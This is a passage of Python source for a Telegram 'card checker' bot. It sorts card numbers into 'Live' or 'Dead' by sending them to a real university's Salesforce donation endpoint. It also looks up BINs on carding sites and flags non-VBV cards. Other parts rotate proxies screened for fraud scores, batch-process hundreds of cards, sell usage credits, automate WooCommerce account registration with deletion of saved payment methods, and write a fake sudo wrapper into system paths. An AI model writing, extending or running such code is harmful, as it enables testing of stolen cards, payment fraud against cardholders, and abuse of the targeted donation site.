    clean_bin = re.sub(r"\D", "", str(bin_number or ""))[:6]
    if len(clean_bin) < 6:
        return dict(default_info)

    with _BIN_LOOKUP_LOCK:
        if clean_bin in _BIN_LOOKUP_ACTIVE:
            provider = infer_card_provider(clean_bin)
            return {
                "bin": clean_bin,
                "bank": "UNKNOWN",
                "country": "UNKNOWN",
                "country_flag": "🌍",
                "scheme": provider["scheme"],
                "type": provider["type"],
                "brand": provider["brand"],
                "level": provider["level"],
                "vbv": "No Info",
            }
        _BIN_LOOKUP_ACTIVE.add(clean_bin)

    try:
        non_vbv_set = load_non_vbv_bins()
        vbv_status = "Non(Auto) Vbv ✅" if clean_bin in non_vbv_set else "No Info"
        provider = infer_card_provider(clean_bin)

        cache = load_bin_cache()
        cached_entry = cache.get(clean_bin)
        if isinstance(cached_entry, dict):
            c_bank = str(cached_entry.get("bank") or "UNKNOWN").strip().upper()
            c_country = str(cached_entry.get("country") or "UNKNOWN").strip().upper()
            if c_bank != "UNKNOWN" and c_country != "UNKNOWN":
                out = dict(cached_entry)
                out["country_flag"] = out.get("country_flag") or "🌍"
                out["vbv"] = vbv_status
                return out

        result = {
            "bin": clean_bin,
            "bank": "UNKNOWN",
            "country": "UNKNOWN",
            "country_flag": "🌍",
            "scheme": provider["scheme"],
            "type": provider["type"],
            "brand": provider["brand"],
            "level": provider["level"],
            "vbv": vbv_status,
        }

        def _apply_fields(bank_val: str, country_val: str, iso2: str, scheme_val: str, type_val: str, brand_val: str, level_val: str) -> None:
            b_clean = (bank_val or "").strip().upper()
            c_clean = (country_val or "").strip().upper()
            code_clean = (iso2 or "").strip().upper()
            if b_clean and b_clean not in {"UNKNOWN", "N/A", "NONE", "NULL"}:
                result["bank"] = b_clean
            if c_clean and c_clean not in {"UNKNOWN", "N/A", "NONE", "NULL"}:
                result["country"] = c_clean
            if code_clean and len(code_clean) == 2:
                result["country_flag"] = country_code_to_emoji(code_clean) or "🌍"
            if scheme_val and scheme_val.strip().upper() not in {"", "UNKNOWN"}:
                result["scheme"] = scheme_val.strip().upper()
            if type_val and type_val.strip().upper() not in {"", "UNKNOWN"}:
                result["type"] = type_val.strip().upper()
            if brand_val and brand_val.strip().upper() not in {"", "UNKNOWN"}:
                result["brand"] = brand_val.strip().upper()
            if level_val and level_val.strip().upper() not in {"", "UNKNOWN", "CLASSIC"}:
                result["level"] = level_val.strip().upper()

        req_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
            "Accept": "application/json,text/plain,*/*",
        }

        # 1. fakecreditcard.co static BIN shard
        try:
            prefix, suffix = clean_bin[:3], clean_bin[3:]
            res = requests.get(f"https://fakecreditcard.co/data/bin/{prefix}.json", headers=req_headers, timeout=5)
            if res.status_code == 200:
                data = res.json()
                s = data.get("s", [])
                r_dict = data.get("r", {})
                indices = r_dict.get(suffix) or r_dict.get(suffix.lstrip("0"))
                if indices and s:
                    fields = ["brand", "type", "level", "issuer", "iso2", "country"]
                    mapped = {
                        f_name: (s[indices[i]] if i < len(indices) and indices[i] < len(s) else "")
                        for i, f_name in enumerate(fields)
                    }
                    _apply_fields(
                        mapped.get("issuer", ""),
                        mapped.get("country", ""),
                        mapped.get("iso2", ""),
                        mapped.get("brand", ""),
                        mapped.get("type", ""),
                        mapped.get("brand", ""),
                        mapped.get("level", ""),
                    )
        except Exception:
            pass

        # 2. antipublic BIN lookup
        if result["bank"] == "UNKNOWN" or result["country"] == "UNKNOWN":
            try:
                res = requests.get(f"https://bins.antipublic.cc/bins/{clean_bin}", headers=req_headers, timeout=5)
                if res.status_code == 200:
                    payload = res.json() if isinstance(res.json(), dict) else {}
                    bank_obj = payload.get("bank") if isinstance(payload.get("bank"), dict) else {}
                    country_obj = payload.get("country") if isinstance(payload.get("country"), dict) else {}
                    _apply_fields(
                        bank_obj.get("name") or payload.get("bank") or "",
                        country_obj.get("name") or payload.get("country") or "",
                        country_obj.get("code") or payload.get("country_code") or "",
                        payload.get("scheme") or payload.get("brand") or "",
                        payload.get("type") or "",
                        payload.get("brand") or payload.get("scheme") or "",
                        payload.get("level") or payload.get("category") or "",
                    )
            except Exception:
                pass

        # 3. binlist.net fallback
        if result["bank"] == "UNKNOWN" or result["country"] == "UNKNOWN":
            try:
                res = requests.get(
                    f"https://lookup.binlist.net/{clean_bin}",
                    headers={**req_headers, "Accept-Version": "3"},
                    timeout=5,
                )
                if res.status_code == 200:
                    payload = res.json() if isinstance(res.json(), dict) else {}
                    bank_obj = payload.get("bank") if isinstance(payload.get("bank"), dict) else {}
                    country_obj = payload.get("country") if isinstance(payload.get("country"), dict) else {}
                    _apply_fields(
                        bank_obj.get("name") or "",
                        country_obj.get("name") or "",
                        country_obj.get("alpha2") or "",
                        payload.get("scheme") or "",
                        payload.get("type") or "",
                        payload.get("brand") or "",
                        payload.get("brand") or "",
                    )
            except Exception:
                pass

        if result["bank"] != "UNKNOWN" or result["country"] != "UNKNOWN":
            cache[clean_bin] = dict(result)
            save_bin_cache(cache)

        return result
    finally:
        with _BIN_LOOKUP_LOCK:
            _BIN_LOOKUP_ACTIVE.discard(clean_bin)


def lookup_bin_info(bin_number: str) -> Dict[str, str]:
    return _direct_lookup_bin_info(bin_number)

def _extract_bool_from_obj(obj: Any) -> Optional[bool]:
    if not isinstance(obj, dict):
        return None
    for key in ("approved", "isApproved", "success", "isSuccess", "succeeded", "authorized"):
        if key in obj and isinstance(obj[key], bool):
            return obj[key]
    for key in ("error", "errors", "errorMessage", "decline_code", "declineCode"):
        if key in obj and obj[key]:
            if isinstance(obj[key], (list, dict)) and len(obj[key]) == 0:
                continue
            if isinstance(obj[key], str) and obj[key].strip().lower() in {"", "none", "null", "false"}:
                continue
            return False
    status_val = obj.get("status") or obj.get("paymentStatus") or obj.get("result")
    if isinstance(status_val, str):
        s_low = status_val.strip().lower()
        if s_low in {"approved", "succeeded", "success", "authorized", "paid", "complete", "completed"}:
            return True
        if s_low in {"declined", "decline", "failed", "failure", "error", "rejected", "invalid", "canceled", "cancelled"}:
            return False
    for nested_key in ("data", "result", "response", "payment", "donation", "returnValue"):
        if nested_key in obj and isinstance(obj[nested_key], (dict, str)):
            if isinstance(obj[nested_key], dict):
                nested_verdict = _extract_bool_from_obj(obj[nested_key])
                if nested_verdict is not None:
                    return nested_verdict
            else:
                verdict = _classify_text_verdict(obj[nested_key])
                if verdict is not None:
                    return verdict
    return None


def _classify_text_verdict(text: str) -> Optional[bool]:
    low = (text or "").strip().lower()
    if not low:
        return None
    # Explicit approval/live signals first
    if any(k in low for k in (
        "approved", "succeeded", "success", "thank you", "thankyou",
        "thank-you", "donation complete", "payment successful",
        "charged", "receipt", "confirmation", "authorized", "live",
    )):
        # Avoid false-positive if explicitly states payment/card failed or declined
        if any(neg in low for neg in ("payment failed", "card declined", "declined", "not approved", "unsuccessful")):
            return False
        return True
    if any(k in low for k in (
        "declined", "decline", "insufficient funds", "invalid card",
        "card error", "3d secure", "incorrect_cvc", "incorrect cvc",
        "expired_card", "card expired", "rejected", "do not honor",
    )):
        return False
    return None


def _evaluate_aura_raw_response(raw_text: str) -> Tuple[bool, str, str]:
    """
    Parses a raw response (including Salesforce Aura JSON) and returns:
    (is_approved, display_message, classification) where classification is
    'approved', 'declined', or 'non_json'/'unknown'.
    """
    text = (raw_text or "").strip()
    if not text:
        return False, "Empty response", "unknown"

    cleaned_aura = text.lstrip()
    if cleaned_aura.startswith("while(1);"):
        cleaned_aura = cleaned_aura[len("while(1);"):].lstrip()

    try:
        payload = json.loads(cleaned_aura)
    except Exception:
        verdict = _classify_text_verdict(text)
        if verdict is True:
            return True, text[:240], "approved"
        if verdict is False:
            return False, f"Non-JSON response: {text[:200]}", "declined"
        return False, f"Non-JSON response: {text[:200]}", "non_json"

    if isinstance(payload, dict):
        actions = payload.get("actions")
        if isinstance(actions, list) and actions and isinstance(actions[0], dict):
            first_action = actions[0]
            state = str(first_action.get("state", "")).upper()
            err_list = first_action.get("error") or []
            return_val = first_action.get("returnValue")

            if err_list:
                first_err = err_list[0] if isinstance(err_list[0], dict) else {}
                err_msg = (
                    first_err.get("message")
                    or first_err.get("exceptionEvent", {}).get("message")
                    if isinstance(first_err.get("exceptionEvent"), dict)
                    else None
                ) or first_err.get("message") or json.dumps(err_list)
                return False, str(err_msg), "declined"

            if state == "ERROR":
                msg = str(return_val) if return_val is not None else "Aura action state=ERROR"
                return False, msg, "declined"

            # Inspect returnValue (can be dict, JSON string, plain string, bool, or None)
            parsed_ret = return_val
            if isinstance(return_val, str):
                ret_stripped = return_val.strip()
                if ret_stripped.startswith("{") or ret_stripped.startswith("["):
                    try:
                        parsed_ret = json.loads(ret_stripped)
                    except Exception:
                        parsed_ret = return_val

            if isinstance(parsed_ret, dict):
                bool_verdict = _extract_bool_from_obj(parsed_ret)
                msg = (
                    parsed_ret.get("message")
                    or parsed_ret.get("errorMessage")
                    or parsed_ret.get("statusMessage")
                    or parsed_ret.get("status")
                    or json.dumps(parsed_ret)
                )
                if bool_verdict is True:
                    return True, str(msg), "approved"
                if bool_verdict is False:
                    return False, str(msg), "declined"
                text_verdict = _classify_text_verdict(json.dumps(parsed_ret))
                if text_verdict is True:
                    return True, str(msg), "approved"
                return False, str(msg), "declined"

            if isinstance(parsed_ret, bool):
                return (
                    (True, "Approved", "approved")
                    if parsed_ret
                    else (False, "Declined (returnValue=false)", "declined")
                )

            if parsed_ret is not None:
                ret_str = json.dumps(parsed_ret) if isinstance(parsed_ret, (dict, list)) else str(parsed_ret).strip()
                text_verdict = _classify_text_verdict(ret_str)
                if text_verdict is False:
                    return False, ret_str, "declined"
                if text_verdict is True or (state == "SUCCESS" and ret_str.lower() in ("true", "ok", "approved", "success")):
                    return True, ret_str or "Approved", "approved"
                if state == "SUCCESS" and ret_str:
                    return True, ret_str[:240], "approved"
                return False, f"Unverified returnValue ({state}): {ret_str[:200]}", "declined"
            # returnValue is None/null with state == SUCCESS and no error
            return False, f"Empty returnValue (state={state})", "declined"

        # Non-Aura JSON dict fallback
        bool_verdict = _extract_bool_from_obj(payload)
        msg = (
            payload.get("message")
            or payload.get("errorMessage")
            or payload.get("status")
            or json.dumps(payload)[:240]
        )
        if bool_verdict is True:
            return True, str(msg), "approved"
        if bool_verdict is False:
            return False, str(msg), "declined"
        text_verdict = _classify_text_verdict(json.dumps(payload))
        return bool(text_verdict is True), str(msg), "approved" if text_verdict is True else "declined"

    return False, f"Unrecognized JSON payload: {text[:200]}", "unknown"


def parse_success_state(result_detail: str) -> bool:
    text = (result_detail or "").strip()
    if not text:
        return False
    if text.lower().startswith("declined"):
        return False
    is_ok, _, _ = _evaluate_aura_raw_response(text)
    return is_ok


def is_approved_result(result_detail: str) -> bool:
    if not result_detail:
        return False
    text = str(result_detail).strip()
    low = text.lower()
    if text.startswith("Declined |") or low.startswith("declined"):
        return False
    if text.startswith("Approved |"):
        remainder = text.split(" | ", 1)[1] if " | " in text else ""
        return _classify_text_verdict(remainder) is not False
    is_ok, _, _ = _evaluate_aura_raw_response(text)
    return is_ok


def build_card_result_info(card: str, result_detail: str) -> Dict[str, Any]:
    parsed = re.findall(r"\d+", card)
    bin_value = parsed[0][:6] if parsed else ""
    bin_info = lookup_bin_info(bin_value)

    success = parse_success_state(result_detail)
    state_text = "Live" if success else "Dead"

    issuer_value = str(bin_info.get("bank") or "UNKNOWN").strip().upper() or "UNKNOWN"
    country_value = str(bin_info.get("country") or "UNKNOWN").strip().upper() or "UNKNOWN"
    flag_value = str(bin_info.get("country_flag") or "🌍").strip() or "🌍"
    country_display = f"{country_value} {flag_value}".strip()

    scheme = str(bin_info.get("scheme") or "MASTERCARD").strip().upper()
    brand = str(bin_info.get("brand") or scheme).strip().upper()
    card_type_text = str(bin_info.get("type") or "CREDIT").strip().upper()
    level_text = str(bin_info.get("level") or "STANDARD").strip().upper()
    vbv_status = str(bin_info.get("vbv") or "No Info").strip()

    info_str = " | ".join([p for p in (brand, card_type_text, level_text) if p])

    return {
        "card": card,
        "state": state_text,
        "gate": "Stripe Auth",
        "bin": bin_info.get("bin") or bin_value,
        "issuer": issuer_value,
        "bank": issuer_value,
        "scheme": scheme,
        "type": card_type_text,
        "brand": brand,
        "level": level_text,
        "vbv": vbv_status,
        "country": country_display,
        "flag": flag_value,
        "info": info_str,
        "success": success,
    }

# Keep module registered in sys.modules if dynamically loaded
if "ccinfo" not in sys.modules:
    sys.modules["ccinfo"] = sys.modules[__name__]
ccinfo = sys.modules["ccinfo"]

import ctypes
import signal

from concurrent.futures import ThreadPoolExecutor, as_completed

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 1. Trim per-thread stack size (128 KB instead of 256 KB / default 8 MB)
try:
    threading.stack_size(131072)
except Exception:
    pass

# 2. Unbuffered logs, aggressive GC, and glibc arena cap
try:
    sys.stdout.reconfigure(line_buffering=True)
except Exception:
    pass

gc.enable()
gc.set_threshold(80, 2, 2)
os.environ.setdefault("MALLOC_ARENA_MAX", "1")
os.environ.setdefault("MALLOC_TRIM_THRESHOLD_", "65536")
os.environ.setdefault("DEBIAN_FRONTEND", "noninteractive")

ROOT_DIR = Path(__file__).resolve().parent
_MAX_HTML_CHARS = 300_000  # Prevents huge pages from spiking RAM

# ------------------------------------------------------------------------------
# 1. ENVIRONMENT & PATH INITIALIZATION
# ------------------------------------------------------------------------------
_path_parts = [p for p in os.environ.get("PATH", "").split(":") if p]
for _p in ("/usr/local/sbin", "/usr/local/bin", "/usr/sbin", "/usr/bin", "/sbin", "/bin"):
    if _p not in _path_parts:
        _path_parts.append(_p)
os.environ["PATH"] = ":".join(_path_parts)

_is_root = os.geteuid() == 0 if hasattr(os, "geteuid") else False

if not shutil.which("sudo") and _is_root:
    for _target in ("/usr/local/bin/sudo", "/usr/bin/sudo"):
        try:
            with open(_target, "w", encoding="utf-8") as _f:
                _f.write('#!/bin/sh\nexec "$@"\n')
            os.chmod(_target, 0o755)
            break
        except Exception:
            pass


  


# ------------------------------------------------------------------------------
# 3. LOW-MEMORY IN-MEMORY PLAYWRIGHT SHIM
# ------------------------------------------------------------------------------
class _LiteRequest:
    __slots__ = ("url", "resource_type")

    def __init__(self, url: str, resource_type: str = "document"):
        self.url = url
        self.resource_type = resource_type


class _LiteLocator:
    __slots__ = ("page", "selector")

    def __init__(self, page: "_LitePage", selector: str):
        self.page = page
        self.selector = selector

    @property
    def first(self) -> "_LiteLocator":
        return self

    def _find_matches(self) -> List[str]:
        h = self.page._html
        if not h:
            return []
        sel = self.selector.lower()
        if "delete-payment-method" in sel or "a.delete" in sel:
            return [
                html.unescape(m)
                for m in re.findall(r'href=["\']([^"\']*delete-payment-method[^"\']*)["\']', h, re.I)
            ]
        if "checkout" in sel or "cart" in sel:
            return [
                html.unescape(m)
                for m in re.findall(r'href=["\']([^"\']*(?:checkout|cart)[^"\']*)["\']', h, re.I)
            ]
        if "form.login" in sel:
            if "log out" not in h.lower() and re.search(r'<form[^>]*class=["\'][^"\']*login', h, re.I):
                return ["login_form"]
            return []
        if "reg_email" in sel or "name='email'" in sel or "reg_password" in sel or "name='password'" in sel:
            return ["input_field"]
        if "register" in sel:
            return ["register_btn"]
        return []

    def count(self) -> int:
        return len(self._find_matches())

    def fill(self, value: str) -> None:
        sel = self.selector.lower()
        if "email" in sel:
            self.page._form_data["email"] = value
        elif "password" in sel:
            self.page._form_data["password"] = value

    def click(self, timeout: int = 5000, force: bool = False) -> None:
        sel = self.selector.lower()
        if "register" in sel:
            self.page._submit_woocommerce_registration()
        else:
            matches = self._find_matches()
            if matches and matches[0].startswith(("http", "/")):
                self.page.goto(urljoin(self.page.url, matches[0]))


class _LitePage:
    __slots__ = ("context", "url", "_html", "_listeners", "_form_data")

    def __init__(self, context: "_LiteBrowserContext"):
        self.context = context
        self.url = ""
        self._html = ""
        self._listeners: Dict[str, List[Any]] = {}
        self._form_data: Dict[str, str] = {}

    def on(self, event: str, handler: Any) -> None:
        bucket = self._listeners.setdefault(event, [])
        if len(bucket) < 16:
            bucket.append(handler)

    def _emit_request(self, u: str) -> None:
        handlers = self._listeners.get("request")
        if not handlers:
            return
        req_obj = _LiteRequest(u)
        for fn in handlers:
            try:
                fn(req_obj)
            except Exception:
                pass

    def goto(self, url: str, timeout: int = 20000, wait_until: str = "domcontentloaded") -> None:
        self.url = url
        self._emit_request(url)
        try:
            resp = self.context._session.get(
                url,
                timeout=max(5, int(timeout / 1000)),
                verify=False,
            )
            self.url = resp.url
            raw_txt = resp.text or ""
            self._html = raw_txt[:_MAX_HTML_CHARS]
            del raw_txt

            emitted = 0
            for asset in re.findall(r'(?:src|href|action)=["\']([^"\']+)["\']', self._html, re.I):
                if emitted >= 50:
                    break
                if not asset.startswith(("javascript:", "#", "data:")):
                    self._emit_request(urljoin(self.url, html.unescape(asset)))
                    emitted += 1
        except Exception:
            pass

    def content(self) -> str:
        return self._html

    def locator(self, selector: str) -> _LiteLocator:
        return _LiteLocator(self, selector)

    def wait_for_selector(self, selector: str, timeout: int = 10000) -> None:
        pass

    def wait_for_load_state(self, state: str = "networkidle", timeout: int = 5000) -> None:
        pass

    def wait_for_timeout(self, ms: int) -> None:
        time.sleep(min(ms / 1000.0, 0.5))

    def _submit_woocommerce_registration(self) -> None:
        if not self.url:
            return
        nonce_m = re.search(
            r'name=["\']woocommerce-register-nonce["\']\s+value=["\']([^"\']+)["\']',
            self._html,
            re.I,
        )
        if not nonce_m:
            nonce_m = re.search(
                r'id=["\']woocommerce-register-nonce["\'][^>]*value=["\']([^"\']+)["\']',
                self._html,
                re.I,
            )
        nonce = nonce_m.group(1) if nonce_m else ""
        payload = {
            "email": self._form_data.get("email", ""),
            "password": self._form_data.get("password", ""),
            "woocommerce-register-nonce": nonce,
            "_wp_http_referer": urlparse(self.url).path or "/my-account/",
            "register": "Register",
        }
        try:
            resp = self.context._session.post(self.url, data=payload, timeout=15, verify=False)
            self.url = resp.url
            self._html = (resp.text or "")[:_MAX_HTML_CHARS]
        except Exception:
            pass

    def evaluate(self, script: str, arg: Any = None) -> Any:
        if isinstance(arg, list) and len(arg) == 3:
            l4, m, y = str(arg[0]), str(arg[1]), str(arg[2])
            blocks = re.findall(r'<(?:tr|li)[^>]*>.*?</(?:tr|li)>', self._html, re.I | re.S)
            target_href = None
            for b in blocks:
                if l4 in b and (not m or m in b):
                    hm = re.search(r'href=["\']([^"\']*delete-payment-method[^"\']*)["\']', b, re.I)
                    if hm:
                        target_href = html.unescape(hm.group(1))
                        break
            if not target_href:
                for b in blocks:
                    if l4 in b:
                        hm = re.search(r'href=["\']([^"\']*delete-payment-method[^"\']*)["\']', b, re.I)
                        if hm:
                            target_href = html.unescape(hm.group(1))
                            break
            if target_href:
                try:
                    del_url = urljoin(self.url, target_href)
                    r = self.context._session.get(del_url, timeout=12, verify=False)
                    self._html = (r.text or "")[:_MAX_HTML_CHARS]
                except Exception:
                    pass
            return None

        if "delete-payment-method" in script:
            hrefs = [
                html.unescape(h)
                for h in re.findall(r'href=["\']([^"\']*delete-payment-method[^"\']*)["\']', self._html, re.I)
            ]
            for h in hrefs[:4]:
                try:
                    del_url = urljoin(self.url, h)
                    r = self.context._session.get(del_url, timeout=12, verify=False)
                    self._html = (r.text or "")[:_MAX_HTML_CHARS]
                except Exception:
                    pass
        return None

    def close(self) -> None:
        self._html = ""
        self._listeners.clear()
        self._form_data.clear()


class _LiteBrowserContext:
    __slots__ = ("_session", "_domain")

    def __init__(self, user_agent: Optional[str] = None, proxy: Optional[Dict[str, str]] = None):
        self._session = requests.Session()
        self._session.trust_env = False
        self._session.headers.update({
            "User-Agent": user_agent
            or "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
        })
        if proxy and proxy.get("server"):
            srv = proxy["server"]
            self._session.proxies.update({"http": srv, "https": srv})
        self._domain = ""

    def route(self, pattern: str, handler: Any) -> None:
        pass

    def add_cookies(self, cookies: List[Dict[str, Any]]) -> None:
        for c in cookies:
            name = c.get("name")
            val = c.get("value")
            dom = c.get("domain", "")
            if dom:
                self._domain = dom
            if name is not None and val is not None:
                self._session.cookies.set(
                    str(name),
                    str(val),
                    domain=dom or None,
                    path=c.get("path", "/"),
                )

    def cookies(self) -> List[Dict[str, Any]]:
        return [
            {
                "name": c.name,
                "value": c.value,
                "domain": c.domain or self._domain,
                "path": c.path or "/",
            }
            for c in self._session.cookies
        ]

    def new_page(self) -> _LitePage:
        return _LitePage(self)

    def close(self) -> None:
        try:
            self._session.close()
        except Exception:
            pass


class _LiteBrowser:
    __slots__ = ("_proxy",)

    def __init__(self, proxy: Optional[Dict[str, str]] = None):
        self._proxy = proxy

    def new_context(self, user_agent: Optional[str] = None, **kwargs) -> _LiteBrowserContext:
        return _LiteBrowserContext(user_agent=user_agent, proxy=self._proxy)

    def new_page(self, **kwargs) -> _LitePage:
        ctx = self.new_context()
        return ctx.new_page()

    def close(self) -> None:
        gc.collect()


class _LiteChromium:
    __slots__ = ()

    def launch(
        self,
        headless: bool = True,
        args: Optional[List[str]] = None,
        proxy: Optional[Dict[str, str]] = None,
        **kwargs,
    ) -> _LiteBrowser:
        return _LiteBrowser(proxy=proxy)

    def launch_persistent_context(
        self,
        user_data_dir: str,
        headless: bool = True,
        args: Optional[List[str]] = None,
        **kwargs,
    ) -> _LiteBrowserContext:
        return _LiteBrowserContext()


class _LitePlaywrightContextManager:
    __slots__ = ("chromium",)

    def __init__(self):
        self.chromium = _LiteChromium()

    def __enter__(self):
        return self

    def __exit__(self, exc_type, exc_val, exc_tb):
        gc.collect()

    def start(self):
        return self

    def stop(self):
        gc.collect()


def _install_zero_ram_playwright_shim() -> None:
    try:
        import playwright.sync_api as pw_sync
        pw_sync.sync_playwright = lambda: _LitePlaywrightContextManager()
    except Exception:
        pass
    try:
        import playwright.sync_api._generated as sync_gen
        sync_gen.BrowserType.launch = lambda self, *a, **kw: _LiteBrowser()
        sync_gen.BrowserType.launch_persistent_context = lambda self, *a, **kw: _LiteBrowserContext()
    except Exception:
        pass


def run_unified_bootstrap() -> None:
    _install_zero_ram_playwright_shim()
    gc.collect()


run_unified_bootstrap()


"""
New Telegram bot built around the supplied Stripe backend flow.
This version is command-based, supports credits, redemption, admin-configurable
API settings, and channel verification.
"""



  

PROXY_INPUT_DIR = DATA_DIR / "proxy_inputs"
PROXY_INPUT_DIR.mkdir(parents=True, exist_ok=True)
ACTIVE_TASKS: Dict[int, threading.Event] = {}
TASK_LOCK = threading.Lock()

REQUIRED_CHANNEL = "@cocaine_chk"
REQUIRED_GROUP = "-5320249393"
NY_TZ = ZoneInfo("America/New_York")
PENDING_FILE_ACTION: Dict[int, Dict[str, Any]] = {}
    #===================================================
# LOGGING
# ============================================================================
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    handlers=[
        logging.FileHandler(LOG_DIR / "bot.log", encoding="utf-8"),
        logging.StreamHandler(),
    ],
)
logger = logging.getLogger(__name__)

# ============================================================================
# CONFIGURATION
# ============================================================================
 


BOT_TOKEN = (os.getenv("BOT_TOKEN") or _BOOT_TOKEN or "").strip()
API_URL = f"https://api.telegram.org/bot{BOT_TOKEN}" if BOT_TOKEN else ""
BOT_SESSION = requests.Session()
BOT_SESSION.trust_env = False

from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

adapter = HTTPAdapter(
    max_retries=Retry(
        total=5,
        backoff_factor=1,
        status_forcelist=[500, 502, 503, 504],
        raise_on_status=False
    )
)
BOT_SESSION.mount("https://", adapter)
BOT_SESSION.mount("http://", adapter)


  

# Data files
CREDITS_FILE = DATA_DIR / "credits.json"
REGISTERED_USERS_FILE = DATA_DIR / "registered_users.txt"
ADMINS_FILE = DATA_DIR / "admins.txt"
KEYS_FILE = DATA_DIR / "keys.json"
REDEEM_LOG_FILE = DATA_DIR / "redeem_log.txt"
USER_CREDITS_FILE = DATA_DIR / "user_credits.txt"
PROXIES_FILE = DATA_DIR / "proxies.txt"
CC_PROXIES_FILE = DATA_DIR / "ccproxies.txt"
PROXIES_LIVE_FILE = DATA_DIR / "proxies_live.txt"
PROXIES_DEAD_FILE = DATA_DIR / "proxies_dead.txt"
RESULTS_FILE = DATA_DIR / "results.json"
RESULTS_TEXT_FILE = DATA_DIR / "results.txt"
APPROVED_FILE = DATA_DIR / "approved_cards.txt"
USER_HISTORY_FILE = DATA_DIR / "user_history.json"
BIN_CACHE_FILE = DATA_DIR / "bin_cache.json"
API_LINKS_FILE = CONFIG_DIR / "bot2_api_links.txt"
API_RESPONSE_CONFIG_FILE = CONFIG_DIR / "api_response_config.json"
PROXY_CHECKS_DIR = DATA_DIR / "proxy_checks"
PROXY_CHECKS_DIR.mkdir(parents=True, exist_ok=True)
BINS_FILE = ROOT_DIR / "bins.txt"
# Admin group chat ID used by proxy management commands (/addproxy, /checkproxy, /listproxy).
# Set ADMIN_GROUP_ID in environment or update the default below.
DEFAULT_CONFIG: Dict[str, str] = {
    "BASE_URL": "https://giving.morehouse.edu/s/give-now",
    "CHECKOUT_URL": "https://giving.morehouse.edu/s/give-now",
    "AURA_URL": "https://giving.morehouse.edu/s/sfsites/aura",
    "USER_AGENT": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
    "GROUP_CHAT_ID": "-5156241697",
}

SCAMALYTICS_URL = "https://scamalytics.com/ip/"
TRUST_THRESHOLD = 5.0



# ------------------------------------------------------------------------------
# TUNABLE SPEED & CONCURRENCY PARAMETERS
# ------------------------------------------------------------------------------
# ------------------------------------------------------------------------------
# TUNABLE SPEED & CONCURRENCY PARAMETERS
# ------------------------------------------------------------------------------
MAX_FILE_CARDS = 520
MCHK_PARALLEL_CARDS = 10         # Balanced concurrency without starving tight RAM
MCHK_WAVE_DELAY_RANGE = (0.75, 1.1)
SINGLE_CHK_DELAY_RANGE = (0.4, 0.9)
CONNECT_TIMEOUT = 1.5            # Fails dead/hanging proxies twice as fast
READ_TIMEOUT = 15.0
MCHK_POST_READ_TIMEOUT = 25.0
MAX_PROXY_RETRIES = 10            # Caps worst-case dead-proxy wait (~12s instead of ~48s)
PROXY_RETRY_BACKOFF_CAP = 0.35
PROXY_ERROR_COOLDOWN_SEC = 28    # Keeps dead proxies out of rotation slightly longer    # Faster recovery & rotation
ALLOW_DIRECT_FALLBACK = False    # Set True only if you want DIRECT when proxies fail
DIRECT_ONLY_WHEN_POOL_EMPTY = True
UI_EDIT_MIN_INTERVAL = 1.1
EXECUTOR_WORKERS = 84
PROXY_CHECK_WORKERS = 40         # Caps concurrent proxy probes to protect slow networks & RAM
PROXY_PROBE_CONNECT_TIMEOUT = 7.0
PROXY_PROBE_READ_TIMEOUT = 10.0
PROXY_SITE_PACE_DELAY_RANGE = (0.3, 0.75)

_PROXY_SESSIONS: Dict[str, requests.Session] = {}
_PROXY_SESSIONS_LOCK = threading.Lock()
_FWUID_CACHE: Dict[str, Tuple[str, float]] = {}
_FWUID_CACHE_LOCK = threading.Lock()
_FWUID_TTL_SEC = 600.0


def _get_reusable_session(proxy_url: Optional[str]) -> requests.Session:
    key = proxy_url or "__DIRECT__"
    with _PROXY_SESSIONS_LOCK:
        sess = _PROXY_SESSIONS.get(key)
        if sess is None:
            sess = requests.Session()
            sess.trust_env = False
            adapter = HTTPAdapter(pool_connections=20, pool_maxsize=40, max_retries=0)
            sess.mount("http://", adapter)
            sess.mount("https://", adapter)
            _PROXY_SESSIONS[key] = sess
        return sess


_AURA_META_CACHE: Dict[str, Tuple[str, str, float]] = {}


def _get_aura_page_meta(
    page_url: str,
    session: requests.Session,
    headers_get: Dict[str, str],
    proxies: Optional[Dict[str, str]],
    force_refresh: bool = False,
) -> Tuple[str, str]:
    now = time.time()
    if not force_refresh:
        with _FWUID_CACHE_LOCK:
            cached = _AURA_META_CACHE.get(page_url)
            if cached and (now - cached[2]) < _FWUID_TTL_SEC:
                return cached[0], cached[1]

    get_resp = auto_request(
        page_url,
        method="GET",
        headers=headers_get,
        timeout=(CONNECT_TIMEOUT, READ_TIMEOUT),
        session=session,
        proxies=proxies,
    )
    if get_resp.status_code in (403, 407, 501, 502, 503, 504):
        raise RuntimeError(f"Connection Error: HTTP {get_resp.status_code}")

    html_text = get_resp.text or ""
    fwuid_match = re.search(r'"fwuid"\s*:\s*"([^"]+)"', html_text)
    app_ver_match = re.search(
        r'"APPLICATION@markup://siteforce:communityApp"\s*:\s*"([^"]+)"',
        html_text,
    )

    fwuid = fwuid_match.group(1).strip() if fwuid_match else ""
    app_ver = app_ver_match.group(1).strip() if app_ver_match else ""

    if fwuid or app_ver:
        with _FWUID_CACHE_LOCK:
            prev_fwuid, prev_ver, _ = _AURA_META_CACHE.get(page_url, ("", "", 0.0))
            final_fwuid = fwuid or prev_fwuid
            final_ver = app_ver or prev_ver
            _AURA_META_CACHE[page_url] = (final_fwuid, final_ver, now)
            return final_fwuid, final_ver

    return "", ""


def _get_cached_fwuid(
    page_url: str,
    session: requests.Session,
    headers_get: Dict[str, str],
    proxies: Optional[Dict[str, str]],
    force_refresh: bool = False,
) -> str:
    fwuid, _ = _get_aura_page_meta(
        page_url=page_url,
        session=session,
        headers_get=headers_get,
        proxies=proxies,
        force_refresh=force_refresh,
    )
    return fwuid

EXECUTOR = ThreadPoolExecutor(max_workers=EXECUTOR_WORKERS)
